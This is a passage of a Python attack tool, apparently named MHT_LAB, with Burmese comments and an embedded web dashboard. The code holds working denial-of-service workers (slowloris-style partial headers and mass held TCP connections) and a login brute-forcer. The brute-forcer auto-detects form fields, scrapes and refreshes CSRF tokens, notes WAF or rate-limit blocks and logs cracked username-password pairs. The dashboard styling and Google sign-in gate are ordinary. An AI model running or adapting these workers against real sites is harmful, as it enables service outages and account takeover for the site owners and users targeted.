            try:
                s.sendall(b"X-a: " + str(random.randint(1, 5000)).encode() + b"\r\n")
                stats.hit(200, 0.001)
            except Exception:
                try:
                    s.close()
                except Exception:
                    pass
                socks.remove(s)
                n = open_one()
                if n:
                    socks.append(n)
        time.sleep(float(cfg.get("interval", 5)))

    for s in socks:
        try:
            s.close()
        except Exception:
            pass


def _conn_worker(runner, stats, stop, cfg):
    """Open TCP connections and sit on them."""
    u = urlparse(_target(cfg))
    host = u.hostname
    port = u.port or (443 if u.scheme == "https" else 80)
    use_tls = u.scheme == "https"
    hold = int(cfg.get("sockets", 10))
    socks = []

    def open_one():
        try:
            s = socket.create_connection((host, port), timeout=8)
            if use_tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=host)
            return s
        except Exception:
            return None

    while not stop.is_set():
        while len(socks) < hold:
            s = open_one()
            if s:
                socks.append(s)
                stats.hit(200, 0.001)
            else:
                stats.hit(0, 0.001, error="conn")
                break
        time.sleep(float(cfg.get("interval", 2)))

    for s in socks:
        try:
            s.close()
        except Exception:
            pass


def _mixed_worker(runner, stats, stop, cfg):
    roll = random.random()
    if roll < 0.7:
        _http_worker(runner, stats, stop, cfg)
    elif roll < 0.9:
        _conn_worker(runner, stats, stop, cfg)
    else:
        _slowloris_worker(runner, stats, stop, cfg)


# ---------------------------------------------------------------- brute force

CSRF_PATTERNS = [
    r'name="_csrf"\s+value="([^"]+)"',
    r'name="csrf-token"\s+content="([^"]+)"',
    r'name="csrfmiddlewaretoken"\s+value="([^"]+)"',
    r'name="_token"\s+value="([^"]+)"',
    r'name="authenticity_token"\s+value="([^"]+)"',
]


def _grab_csrf(sess, url, timeout=10):
    try:
        r = sess.get(url, timeout=timeout)
        for pat in CSRF_PATTERNS:
            m = re.search(pat, r.text)
            if m:
                return m.group(1)
    except Exception:
        pass
    return None


FAIL_WORDS = (
    "incorrect", "invalid", "wrong", "failed", "failure", "denied",
    "try again", "not match", "does not exist", "unknown user",
    "မှား", "မမှန်", "မ ှန်",
)


def _has_pw_input(html):
    """type=password ရှိလား — quote မပါတာကိုပါ ဖမ်းတယ် (bug fix)"""
    return re.search(r'<input[^>]*type\s*=\s*["\']?password', html or "", re.I) is not None


def _login_meta(sess, url, timeout):
    """login form ရဲ့ field name တွေကို အလိုအလျောက် ရှာတယ်"""
    try:
        r = sess.get(url, timeout=timeout, allow_redirects=True)
    except Exception:
        return {}
    html = r.text or ""
    uf = pf = csrf = None
    names = set()
    for tag in re.findall(r"<input[^>]*>", html, re.I):
        nm = re.search(r'name\s*=\s*["\']([^"\']+)', tag)
        if not nm:
            continue
        name = nm.group(1)
        names.add(name)
        if re.search(r'type\s*=\s*["\']?password', tag, re.I):
            pf = pf or name
        elif re.search(r'type\s*=\s*["\']?(text|email|tel)', tag, re.I):
            uf = uf or name
    for pat in CSRF_PATTERNS:
        mm = re.search(pat, html)
        if mm:
            csrf = mm.group(1)
            break
    return {"uf": uf, "pf": pf, "csrf": csrf, "names": names,
            "status": r.status_code, "len": len(html)}


def _brute_worker(runner, stats, stop, cfg):
    url = _target(cfg)
    ufield = (cfg.get("user_field") or "").strip()
    pfield = (cfg.get("pass_field") or "").strip()
    success_marker = cfg.get("success_marker", "") or ""
    fail_marker = cfg.get("fail_marker", "") or ""
    auto_csrf = bool(cfg.get("auto_csrf", True))
    auto_fields = bool(cfg.get("auto_fields", True))
    csrf_field = cfg.get("csrf_field", "_csrf") or "_csrf"
    delay = float(cfg.get("delay", 0))
    timeout = float(cfg.get("timeout", 12))
    extra = cfg.get("extra", {}) or {}

    sess = _session(cfg)
    token = None
    if auto_fields or not ufield or not pfield:
        meta = _login_meta(sess, url, timeout)
        det_u, det_p = meta.get("uf"), meta.get("pf")
        names = meta.get("names") or set()
        if det_u and det_p:
            new_u = ufield if (ufield and ufield in names) else det_u
            new_p = pfield if (pfield and pfield in names) else det_p
            if (new_u, new_p) != (ufield, pfield):
                stats.event("fields auto: user=%s pass=%s (ထည့်ထားတာ: %s/%s)"
                            % (new_u, new_p, ufield or "-", pfield or "-"))
            ufield, pfield = new_u, new_p
        elif not (ufield and pfield):
            stats.event("field auto-detect မ အောင်ဘူး — ကိုယ်တိုင် ထည့်ပါ")
        if meta.get("csrf") and not token:
            token = meta["csrf"]
    ufield = ufield or "username"
    pfield = pfield or "password"

    q = cfg.get("_queue")
    hit_users = set()          # lowercase usernames that already produced a hit
    hit_lock = threading.Lock()
    while not stop.is_set():
        try:
            user, pwd = q.get_nowait()
        except Exception:
            return

        # ဒီ account အတွက် password တစ်ခုမှန်ပြီးသားဆိုရင် ကျန်တဲ့ password တွေကို ဆက်မစမ်းတော့ဘူး
        ukey = (user or "").strip().lower()
        with hit_lock:
            if ukey in hit_users:
                stats.skip()
                continue

        if auto_csrf and not token:
            token = _grab_csrf(sess, url, timeout)
        data = {ufield: user, pfield: pwd}
        data.update(extra)
        if token:
            data[csrf_field] = token

        t0 = time.time()
        try:
            r = sess.post(url, data=data, timeout=timeout, allow_redirects=True)
        except requests.Timeout:
            stats.hit(0, time.time() - t0, error="timeout")
            stats.attempt(user, pwd, False)
            continue
        except Exception:
            stats.hit(0, time.time() - t0, error="conn")
            stats.attempt(user, pwd, False)
            continue

        lat = time.time() - t0
        code = r.status_code
        stats.hit(code, lat)
        body = r.text or ""

        if code == 400 and ("verify your" in body.lower() or "unable to verify" in body.lower()):
            # token went stale / Referer missing — refresh once and retry
            stats.event("400 verification မ အောင်ဘူး — token ပြန်ယူပြီး ပြန်စမ်းမယ်")
            token = _grab_csrf(sess, url, timeout)
            if token:
                data[csrf_field] = token
                try:
                    r = sess.post(url, data=data, timeout=timeout, allow_redirects=True)
                    body = r.text or ""
                    code = r.status_code
                    stats.hit(code, time.time() - t0)
                except Exception:
                    pass

        # ---- ပိတ်ခံရလား (rate limit / WAF) ----
        if code in (429, 503) or (code == 403 and not _has_pw_input(body)):
            stats.attempt(user, pwd, False, note="blocked")
            stats.event("BLOCKED  HTTP %s — rate limit/WAF" % code)
            if delay == 0:
                time.sleep(1.0)
            continue

        success = False
        why = ""
        redirected = bool(getattr(r, "history", None))
        low_body = (body or "").lower()[:20000]
        has_err_word = any(w in low_body for w in FAIL_WORDS)
        if success_marker:
            if success_marker in body:
                success = True
                why = 'marker "%s" ပါတယ် · HTTP %s' % (success_marker, code)
            elif redirected and not _has_pw_input(body) and not has_err_word:
                success = True
                why = 'marker "%s" မပါဘူး ဒါပေမဲ့ login redirect ဖြစ်သွားတယ် · HTTP %s' % (success_marker, code)
            else:
                why = 'marker "%s" မပါဘူး · HTTP %s' % (success_marker, code)
        elif fail_marker:
            success = fail_marker not in body
            why = 'fail marker "%s" မပါဘူး · HTTP %s' % (fail_marker, code)
        else:
            still_form = _has_pw_input(body)              # quote မပါတာကိုပါ ဖမ်း
            success = (not still_form) and (not has_err_word) and code in (200, 302)
            why = 'login form မပါ / error စာသား မပါ · HTTP %s' % code

        if success:
            with hit_lock:
                already = ukey in hit_users
                hit_users.add(ukey)
            if not already:
                stats.attempt(user, pwd, True, note=why)
                stats.event("HIT  %s : %s — %s · ဒီ account ကျော်ပြီး ဆက်မစမ်းတော့ဘူး" % (user, pwd, why))
        else:
            stats.attempt(user, pwd, False)

        if delay:
            time.sleep(delay)


# ---------------------------------------------------------------- api

PAGE = r"""<!DOCTYPE html>
<html lang="my">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>MHT_LAB</title>
<link rel="icon" type="image/png" sizes="32x32" href="/favicon-32.png">
<link rel="apple-touch-icon" href="/apple-touch-icon.png">
<link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 64 64'%3E%3Cdefs%3E%3ClinearGradient id='g' x1='0.15' y1='0' x2='0.45' y2='1'%3E%3Cstop offset='0' stop-color='%23c8fff0'/%3E%3Cstop offset='.3' stop-color='%2300ff9c'/%3E%3Cstop offset='1' stop-color='%23008a56'/%3E%3C/linearGradient%3E%3CradialGradient id='bg' cx='50%25' cy='30%25' r='75%25'%3E%3Cstop offset='0' stop-color='%2311402f'/%3E%3Cstop offset='1' stop-color='%2304080a'/%3E%3C/radialGradient%3E%3C/defs%3E%3Crect width='64' height='64' rx='14' fill='url(%23bg)'/%3E%3Crect x='1' y='1' width='62' height='62' rx='13' fill='none' stroke='%2300ff9c' stroke-width='1.4' stroke-opacity='.22'/%3E%3Cpolygon points='15,47 15,13 23.5,13 32,30.5 40.5,13 49,13 49,47 41,47 41,27.5 32,52.5 23,27.5 23,47' fill='url(%23g)'/%3E%3C/svg%3E">
<meta name="theme-color" content="#05070a">
<style>
  :root{
    --bg:#05070a; --panel:#080d11; --panel2:#0b1218; --line:#16232b;
    --txt:#c6e8d6; --dim:#557065; --green:#00ff9c; --green2:#00b874;
    --red:#ff3355; --amber:#ffc14d; --blue:#4da6ff;
  }
  *{box-sizing:border-box;margin:0;padding:0}
  ::selection{background:rgba(0,255,156,.25);color:#fff}
  html,body{height:100%}
  body{
    background:var(--bg); color:var(--txt);
    font-family:ui-monospace,SFMono-Regular,"SF Mono",Menlo,Consolas,monospace;
    font-size:13px; line-height:1.6; padding:0 20px 60px; min-height:100vh;
    -webkit-font-smoothing:antialiased;
  }
  /* ---------- background layers ---------- */
  #rain{position:fixed;inset:0;width:100%;height:100%;z-index:0;opacity:.22;pointer-events:none}
  .grid{
    position:fixed;inset:0;z-index:0;pointer-events:none;
    background-image:linear-gradient(rgba(0,255,156,.045) 1px,transparent 1px),
                     linear-gradient(90deg,rgba(0,255,156,.045) 1px,transparent 1px);
    background-size:44px 44px;
    mask-image:radial-gradient(circle at 50% 0%,#000 0%,transparent 78%);
    -webkit-mask-image:radial-gradient(circle at 50% 0%,#000 0%,transparent 78%);
  }
  .scan{
    position:fixed;inset:0;z-index:1;pointer-events:none;
    background:repeating-linear-gradient(0deg,rgba(0,0,0,.22) 0 1px,transparent 1px 3px);
    opacity:.5;mix-blend-mode:multiply;
  }
  .vignette{position:fixed;inset:0;z-index:1;pointer-events:none;
    background:radial-gradient(ellipse at 50% 35%,transparent 38%,rgba(0,0,0,.6) 100%)}
  .wrap{position:relative;z-index:2;max-width:1200px;margin:0 auto;padding-top:26px}
  .topline{position:fixed;top:0;left:0;right:0;height:2px;z-index:3;
    background:linear-gradient(90deg,transparent,rgba(0,255,156,.55),transparent)}

  /* ---------- header ---------- */
  header{display:flex;align-items:flex-start;gap:16px;flex-wrap:wrap;
         padding-bottom:16px;border-bottom:1px solid var(--line);margin-bottom:0}
  .logo{
    display:flex;align-items:center;gap:10px;
    font-size:26px;font-weight:700;letter-spacing:.06em;line-height:1.15;
    color:var(--green);text-shadow:0 0 18px rgba(0,255,156,.45);
    position:relative;
  }
  .logo .mark{width:31px;height:31px;flex:0 0 auto;
              filter:drop-shadow(0 0 6px rgba(0,255,156,.28))}
  .logo .word{white-space:nowrap}
  .logo .brk{color:var(--dim);font-weight:400}
  .logo .blink{animation:blink 1.05s step-end infinite}
  @keyframes blink{0%,100%{opacity:1}50%{opacity:0}}
  .sub{font-size:10.5px;color:var(--dim);letter-spacing:.16em;margin-top:3px}
  .hdr-right{margin-left:auto;display:flex;align-items:center;gap:10px;flex-wrap:wrap}
  .pill{
    display:inline-flex;align-items:center;gap:7px;font-size:11px;letter-spacing:.06em;
    border:1px solid var(--line);background:rgba(0,255,156,.03);
    padding:5px 11px;border-radius:2px;color:var(--dim);text-transform:uppercase;
  }
  .live{width:7px;height:7px;background:var(--dim);border-radius:50%;display:inline-block}
  .live.on{background:var(--green);box-shadow:0 0 9px var(--green);animation:pulse 1.15s infinite}
  @keyframes pulse{0%,100%{opacity:1}50%{opacity:.25}}
  #token{
    width:190px;background:var(--panel2);border:1px solid var(--line);color:var(--green);
    border-radius:2px;padding:5px 9px;font-size:11px;font-family:inherit;outline:none;
  }
  #token:focus{border-color:var(--green2);box-shadow:0 0 0 1px rgba(0,255,156,.15)}

  /* ---------- terminal bar ---------- */
  .termbar{
    display:flex;align-items:center;gap:10px;flex-wrap:wrap;
    background:#070b0f;
    border:1px solid var(--line);border-top:none;padding:9px 14px;
    font-size:12px;color:var(--dim);
  }
  .termbar .p{color:var(--green2)}
  .termbar b{color:var(--txt);font-weight:400;max-width:520px;overflow:hidden;
             text-overflow:ellipsis;white-space:nowrap;display:inline-block;vertical-align:bottom}
  .caret{color:var(--green);animation:blink 1.05s step-end infinite}
  .termbar .sp{margin-left:auto;color:var(--dim);font-size:11px}

  /* ---------- tabs ---------- */
  .tabs{display:flex;gap:8px;margin:20px 0 16px;position:relative}
  .tab{
    padding:7px 16px;border:1px solid var(--line);background:var(--panel);
    color:var(--dim);cursor:pointer;font-size:12px;letter-spacing:.08em;
    text-transform:uppercase;border-radius:2px;transition:.14s;user-select:none;
  }
  .tab:hover{color:var(--txt);border-color:var(--green2)}
  .tab.on{color:#04120c;background:var(--green);border-color:var(--green);
          box-shadow:0 0 16px rgba(0,255,156,.35);font-weight:700}

  /* ---------- layout ---------- */
  .grid2{display:grid;grid-template-columns:1fr 1fr;gap:14px}
  @media(max-width:900px){.grid2{grid-template-columns:1fr}}

  .card{
    position:relative;background:var(--panel);border:1px solid var(--line);
    border-radius:2px;padding:20px 20px 18px;
  }
  .card::before,.card::after{
    content:"";position:absolute;width:11px;height:11px;pointer-events:none;
  }
  .card::before{top:-1px;left:-1px;border-top:1px solid var(--green2);border-left:1px solid var(--green2)}
  .card::after{bottom:-1px;right:-1px;border-bottom:1px solid var(--green2);border-right:1px solid var(--green2)}
  .card h2{
    font-size:10.5px;letter-spacing:.18em;text-transform:uppercase;
    color:var(--green2);margin-bottom:16px;font-weight:600;
    display:flex;align-items:center;gap:8px;
  }
  .card h2::after{content:"";flex:1;height:1px;background:var(--line)}

  label{display:block;font-size:10.5px;letter-spacing:.1em;text-transform:uppercase;
        color:var(--dim);margin:13px 0 5px}
  input,select,textarea{
    width:100%;background:var(--panel2);border:1px solid var(--line);color:var(--txt);
    border-radius:2px;padding:8px 10px;font-size:12.5px;font-family:inherit;outline:none;
    transition:.14s;
  }
  input:focus,select:focus,textarea:focus{
    border-color:var(--green2);box-shadow:0 0 0 1px rgba(0,255,156,.14),0 0 14px rgba(0,255,156,.08)
  }
  input::placeholder,textarea::placeholder{color:#33473d}
  select{appearance:none;cursor:pointer;
    background-image:linear-gradient(45deg,transparent 50%,var(--green2) 50%),
                     linear-gradient(135deg,var(--green2) 50%,transparent 50%);
    background-position:calc(100% - 15px) 50%,calc(100% - 10px) 50%;
    background-size:5px 5px,5px 5px;background-repeat:no-repeat}
  textarea{resize:vertical;min-height:62px;font-size:12px}
  .row{display:grid;grid-template-columns:1fr 1fr;gap:10px}
  .row3{display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px}
  .chk{display:flex;align-items:center;gap:8px;font-size:11.5px;color:var(--dim);margin-top:14px}
  .chk input{width:14px;height:14px;accent-color:var(--green);cursor:pointer}
  .chk label{margin:0;text-transform:none;letter-spacing:0;font-size:11.5px;cursor:pointer}

  button{font-family:inherit;font-size:12.5px;letter-spacing:.1em;text-transform:uppercase;
         border-radius:2px;padding:11px 18px;cursor:pointer;transition:.14s;border:1px solid transparent}
  .btn-run{background:var(--green);color:#03130b;width:100%;margin-top:18px;font-weight:700;
           box-shadow:0 0 20px rgba(0,255,156,.28)}
  .btn-run:hover{background:#5affc4;box-shadow:0 0 28px rgba(0,255,156,.5)}
  .btn-run:disabled{background:#1b2a24;color:#3d5b4e;box-shadow:none;cursor:not-allowed}
  .btn-stop{background:transparent;color:var(--red);border:1px solid rgba(255,51,85,.45);
            width:100%;margin-top:8px}
  .btn-stop:hover{background:rgba(255,51,85,.1);border-color:var(--red)}
  .btn-stop:disabled{opacity:.3;cursor:not-allowed}
  .btn-sm{background:var(--panel2);color:var(--dim);border:1px solid var(--line);padding:7px 11px;font-size:11px}
  .btn-sm:hover{color:var(--green);border-color:var(--green2)}
  .presets{display:grid;grid-template-columns:1fr 1fr;gap:7px}
  .presets .btn-sm{text-transform:none;letter-spacing:.02em;text-align:left}
  a.btn-sm{display:inline-flex;align-items:center;text-decoration:none;text-transform:uppercase;
           letter-spacing:.08em}
  /* ---------- artex panel ---------- */
  .ax-task{padding:6px 0;border-bottom:1px dashed rgba(22,35,43,.9);cursor:pointer}
  .ax-task:last-child{border-bottom:none}
  .ax-task .ax-id{color:var(--green2)}
  .ax-task .ax-st{color:var(--amber);text-transform:uppercase;font-size:10px;letter-spacing:.08em}
  .ax-task.run .ax-st{color:var(--green)}
  .ax-task.done .ax-st{color:var(--dim)}
  .ax-task.sel{background:rgba(0,255,156,.05)}
  .ax-live-row{padding:2px 0;border-bottom:1px dashed rgba(22,35,43,.55);word-break:break-word}
  .ax-live-row:last-child{border-bottom:none}
  .ax-live-ts{color:var(--dim);margin-right:6px}
  .ax-live-w{color:var(--green2);margin-right:6px}
  .ax-live-row.tool .ax-live-t{color:var(--green)}
  .ax-live-row.err .ax-live-t{color:#ff3355}
  .ax-live-row.res .ax-live-t{color:var(--amber)}
  .ax-live-row.sys .ax-live-t{color:var(--dim)}
  .ax-sev{font-weight:700;text-transform:uppercase;font-size:10px;letter-spacing:.06em}
  .ax-sev.critical,.ax-sev.high{color:var(--red)}
  .ax-sev.medium{color:var(--amber)}
  .ax-sev.low{color:var(--blue)}
  .ax-finding{padding:4px 0;line-height:1.55}
  .ax-finding .ax-sum{color:var(--dim);font-size:11px}
  .ax-finding.clickable{cursor:pointer;padding:5px 6px;margin:0 -6px;border-radius:2px}
  .ax-finding.clickable:hover{background:rgba(0,255,156,.07)}
  .ax-finding .ax-more{color:var(--green2);font-size:10px;margin-left:6px;white-space:nowrap}
  .ax-cred{color:var(--green);font-size:11.5px;margin-top:2px;word-break:break-all}
  .ax-cred .ax-cred-why{color:var(--dim);font-size:10px;margin-left:6px}
  .ax-credbox{background:#060a0d;border:1px solid rgba(0,255,156,.32);border-radius:2px;padding:9px 12px;font-size:12.5px;line-height:1.8}
  .ax-credrow{word-break:break-all}
  .ax-credrow b{color:var(--green)}
  .ax-cred-sep{color:var(--dim);margin:0 2px}
  .ax-credrow .ax-cred-why{color:var(--dim);font-size:10.5px;margin-left:8px}
  .ax-credrow .ax-cred-bid{color:var(--blue);font-size:10px;margin-left:8px;white-space:nowrap}
  .ax-lang{display:inline-flex;border:1px solid var(--line);border-radius:2px;overflow:hidden;vertical-align:middle}
  .ax-lang button{background:transparent;border:0;color:var(--dim);font-size:10px;letter-spacing:.05em;padding:3px 9px;cursor:pointer;text-transform:none;line-height:1.5}
  .ax-lang button.on{background:rgba(0,255,156,.13);color:var(--green)}
  .ax-trnote{color:var(--amber);font-size:10.5px;margin-top:6px}
  .ax-act{margin-left:6px;padding:2px 7px;font-size:10px}
  .ax-act.ax-del{color:#ff3355;border-color:rgba(255,51,85,.45)}
  .ax-act.ax-del:hover{background:rgba(255,51,85,.12)}
  .ax-modal{position:fixed;inset:0;z-index:70;background:rgba(3,8,7,.84);backdrop-filter:blur(4px);-webkit-backdrop-filter:blur(4px);display:flex;align-items:flex-start;justify-content:center;padding:28px 14px;overflow:auto}
  .ax-modal[hidden]{display:none}
  .ax-modal-card{width:min(880px,100%);background:var(--panel);border:1px solid var(--line);border-radius:4px;padding:18px 20px 22px;box-shadow:0 24px 70px rgba(0,0,0,.6)}
  .ax-modal-head{display:flex;align-items:flex-start;gap:12px;justify-content:space-between}
  .ax-modal-title{font-size:15px;font-weight:700;line-height:1.45;word-break:break-word}
  .ax-x{background:transparent;border:1px solid var(--line);color:var(--dim);cursor:pointer;font-size:11px;letter-spacing:.06em;padding:3px 9px;border-radius:2px;line-height:1.4;white-space:nowrap;text-transform:uppercase}
  .ax-x:hover{color:var(--red);border-color:rgba(255,51,85,.5)}
  .ax-sec{margin-top:16px}
  .ax-sec h3{font-size:10px;letter-spacing:.14em;text-transform:uppercase;color:var(--dim);font-weight:600;margin-bottom:6px}
  .ax-box{background:#060a0d;border:1px solid var(--line);border-radius:2px;padding:10px 12px;font-size:12px;line-height:1.65;white-space:pre-wrap;word-break:break-word;max-height:280px;overflow:auto;color:var(--txt)}
  .ax-md{background:#060a0d;border:1px solid var(--line);border-radius:2px;padding:12px 14px;font-size:12px;line-height:1.7;max-height:360px;overflow:auto}
  .ax-md .h{color:var(--green);font-weight:700;margin-top:12px;margin-bottom:2px}
  .ax-md .h:first-child{margin-top:0}
  .ax-md ul{margin:4px 0 6px 18px}
  .ax-md code{color:var(--green2)}
  .ax-bind{border:1px solid var(--line);border-radius:2px;padding:8px 10px;margin-top:8px;background:rgba(255,255,255,.015)}
  .ax-bind-head{display:flex;flex-wrap:wrap;gap:8px;align-items:center;font-size:11.5px}
  .ax-role{font-size:10px;text-transform:uppercase;letter-spacing:.08em;padding:1px 6px;border-radius:2px;border:1px solid var(--line);color:var(--green2)}
  .ax-role.proof{color:var(--red);border-color:rgba(255,51,85,.4)}
  .ax-role.baseline{color:var(--blue);border-color:rgba(77,166,255,.35)}
  .ax-bind pre{background:#060a0d;border:1px solid var(--line);border-radius:2px;padding:7px 9px;font-size:11px;line-height:1.55;white-space:pre-wrap;word-break:break-word;max-height:170px;overflow:auto;margin-top:4px;color:var(--txt)}
  .ax-bind .lbl{font-size:10px;letter-spacing:.1em;text-transform:uppercase;color:var(--dim);margin-top:8px}
  .hint{font-size:11px;color:var(--dim);margin-top:10px;line-height:1.6}
  .hint:empty{display:none}
  /* ---------- auth gate ---------- */
  .auth-gate{position:fixed;inset:0;z-index:60;display:flex;align-items:center;justify-content:center;background:rgba(3,8,7,.88);backdrop-filter:blur(6px);-webkit-backdrop-filter:blur(6px);padding:20px}
  .auth-gate[hidden]{display:none}
  .auth-card{width:min(440px,94vw);border:1px solid var(--line);border-radius:16px;background:var(--panel);padding:28px 24px;text-align:center;box-shadow:0 24px 70px rgba(0,0,0,.55)}
  .auth-card h1{font-size:20px;letter-spacing:.1em;color:var(--green);text-shadow:0 0 18px rgba(0,255,156,.4);margin:0 0 10px}
  .auth-card p{font-size:12px;color:var(--dim);line-height:1.75;margin:0 0 18px}
  .gbtn{display:inline-flex;align-items:center;gap:10px;background:#fff;color:#1f1f1f;border:0;border-radius:10px;padding:11px 20px;font-weight:600;font-size:14px;cursor:pointer;font-family:inherit}
  .gbtn:hover{background:#eef1ef}
  .gbtn svg{width:18px;height:18px}
  .auth-user{font-size:12px;color:var(--green);margin-top:12px;word-break:break-all;min-height:1px}
  .auth-actions{display:flex;gap:8px;justify-content:center;margin-top:14px;flex-wrap:wrap}
  .acct{position:relative}
  .acct-btn{display:flex;align-items:center;gap:8px;cursor:pointer;font-family:inherit;background:transparent;color:inherit;text-transform:none;letter-spacing:0}
  .acct-btn img{width:22px;height:22px;border-radius:50%;display:none}
  .acct-btn img[src]{display:block}
  .acct-btn img[src] ~ #userIco{display:none}
  .acct-btn .caret{font-size:10px;opacity:.7}
  .acct-menu{position:absolute;right:0;top:calc(100% + 6px);min-width:210px;background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:6px;z-index:50;box-shadow:0 16px 40px rgba(0,0,0,.5);display:flex;flex-direction:column;gap:4px}
  .acct-menu[hidden]{display:none}
  .acct-menu button{background:transparent;border:0;color:var(--txt);font-family:inherit;font-size:12px;text-align:left;padding:9px 12px;border-radius:8px;cursor:pointer;width:100%;text-transform:none;letter-spacing:0}
  .acct-menu button:hover{background:rgba(0,255,156,.08);color:var(--green)}
  .acct-menu #acctSignOut:hover{background:rgba(255,51,85,.1);color:var(--red)}
  /* ---------- members panel ---------- */
  .mstat{display:grid;grid-template-columns:repeat(3,1fr);gap:10px;margin:14px 0}
  .mstat .box{border:1px solid var(--line);border-radius:12px;padding:12px 8px;text-align:center;background:var(--panel2)}
  .mstat .box b{display:block;font-size:22px;color:#e9fff5}
  .mstat .box span{font-size:11px;color:var(--dim)}
  .madd{display:flex;gap:8px;margin:0 0 14px;align-items:stretch}
  .madd input{flex:1 1 auto;min-width:0}
  .madd .btn-run{flex:0 0 auto;width:auto;min-width:110px;padding:0 22px;margin:0}
  .mrow{border:1px solid var(--line);border-radius:12px;padding:12px 14px;margin-bottom:10px;background:var(--panel2);display:flex;flex-direction:column;gap:10px}
  .mrow .top{display:flex;justify-content:space-between;align-items:flex-start;gap:10px}
  .mrow .nm{font-weight:600;font-size:14px;color:#e9fff5}
  .mrow .em{font-size:12px;color:var(--dim);word-break:break-all;margin-top:2px}
  .mrow .badge{font-size:11px;color:var(--blue);margin-left:8px;font-weight:400}
  .mrow .acts{display:flex;gap:8px;flex-wrap:wrap}
  .mrow .acts .btn-sm{text-transform:none;letter-spacing:.01em}
  .mrow .acts .approve{color:var(--green);border-color:rgba(0,255,156,.4)}
  .mrow .acts .reject{color:var(--red);border-color:rgba(255,51,85,.4)}
  .mst{font-size:11px;padding:4px 10px;border-radius:999px;border:1px solid var(--line);white-space:nowrap}
  .mst.approved{color:var(--green);border-color:rgba(0,255,156,.35);background:rgba(0,255,156,.07)}
  .mst.pending{color:var(--amber);border-color:rgba(255,193,77,.35);background:rgba(255,193,77,.07)}
  .mst.rejected{color:var(--red);border-color:rgba(255,51,85,.35);background:rgba(255,51,85,.07)}
  .hint::before{content:"> ";color:var(--green2)}
  .hintbox{margin-top:8px}
  .hint-toggle{background:transparent;border:1px solid var(--line);color:var(--green2);font:600 12px/1.2 ui-monospace,SFMono-Regular,Menlo,monospace;padding:3px 9px;border-radius:2px;cursor:pointer;transition:transform .15s,border-color .15s}
  .hint-toggle:hover{border-color:var(--green2)}
  .hint-toggle.open{transform:rotate(90deg);color:var(--green)}
  .hint-body{font-size:11px;color:var(--dim);margin-top:8px;line-height:1.6;padding:7px 10px;border-left:2px solid var(--line);background:rgba(255,255,255,.02)}
  body:not(.hints-ready) .hint{visibility:hidden}

  /* ---------- stats ---------- */
  .stats{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;margin-bottom:8px}
  @media(max-width:760px){.stats{grid-template-columns:repeat(2,1fr)}}
  .stat{background:var(--panel2);border:1px solid var(--line);border-radius:2px;padding:11px 12px;
        position:relative;overflow:hidden}
  .stat::after{content:"";position:absolute;left:0;top:0;bottom:0;width:2px;background:var(--line)}
  .stat .k{font-size:9.5px;letter-spacing:.14em;text-transform:uppercase;color:var(--dim)}
  .stat .v{font-size:21px;font-weight:700;margin-top:2px;font-variant-numeric:tabular-nums;
           color:var(--txt);letter-spacing:-.02em}
  .v.ok{color:var(--green);text-shadow:0 0 12px rgba(0,255,156,.35)}
  .v.bad{color:var(--red);text-shadow:0 0 12px rgba(255,51,85,.3)}
  .v.warn{color:var(--amber)}
  .v small{font-size:11px;color:var(--dim);font-weight:400;margin-left:1px}
  .stat:has(.v.ok)::after{background:var(--green)}
  .stat:has(.v.bad)::after{background:var(--red)}
  .stat:has(.v.warn)::after{background:var(--amber)}

  canvas#chart{width:100%;height:118px;display:block;background:var(--panel2);
               border:1px solid var(--line);border-radius:2px;margin-top:10px}
  .codes{display:flex;flex-wrap:wrap;gap:6px;margin-top:10px}
  .code{font-size:10.5px;padding:2px 8px;border-radius:2px;background:var(--panel2);
        border:1px solid var(--line);color:var(--dim);letter-spacing:.04em}
  .code b{color:var(--green);font-weight:700}

  .log{background:#060a0d;border:1px solid var(--line);border-radius:2px;padding:10px 12px;
       font-size:11.5px;height:118px;overflow-y:auto;color:var(--dim);line-height:1.75}
  .log div::before{content:"> ";color:#2b4237}
  .log .hit{color:var(--green);text-shadow:0 0 10px rgba(0,255,156,.4)}
  .log .hit .hit-why{color:var(--dim);font-size:10px;margin-left:8px;text-shadow:none;font-weight:400}
  .log::-webkit-scrollbar{width:5px}
  .log::-webkit-scrollbar-thumb{background:var(--line);border-radius:2px}
  .log::-webkit-scrollbar-track{background:transparent}

  .notice{
    border-left:2px solid var(--amber);background:#0a0c0a;
    padding:10px 14px;font-size:11.5px;color:#c9a25a;margin:14px 0 18px;line-height:1.7;
  }
  footer{margin-top:34px;padding-top:14px;border-top:1px solid var(--line);
         font-size:10.5px;letter-spacing:.1em;color:#2f463b;text-transform:uppercase;
         display:flex;justify-content:space-between;flex-wrap:wrap;gap:8px}
</style>
</head>
<body>

<div class="auth-gate" id="authGate" hidden>
  <div class="auth-card">
    <h1>MHT<span style="color:#fff">_</span>LAB</h1>
    <p id="authMsg">ဆက်သုံးရန် Google (Gmail) account နဲ့ sign in လုပ်ပါ။</p>
    <button class="gbtn" id="googleBtn">
      <svg viewBox="0 0 48 48" aria-hidden="true"><path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/><path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/><path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/><path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/></svg>
      Sign in with Google
    </button>
    <div class="auth-user" id="authWho"></div>
    <div class="auth-actions">
      <button class="btn-sm" id="authRefresh" style="display:none;text-transform:uppercase">refresh</button>
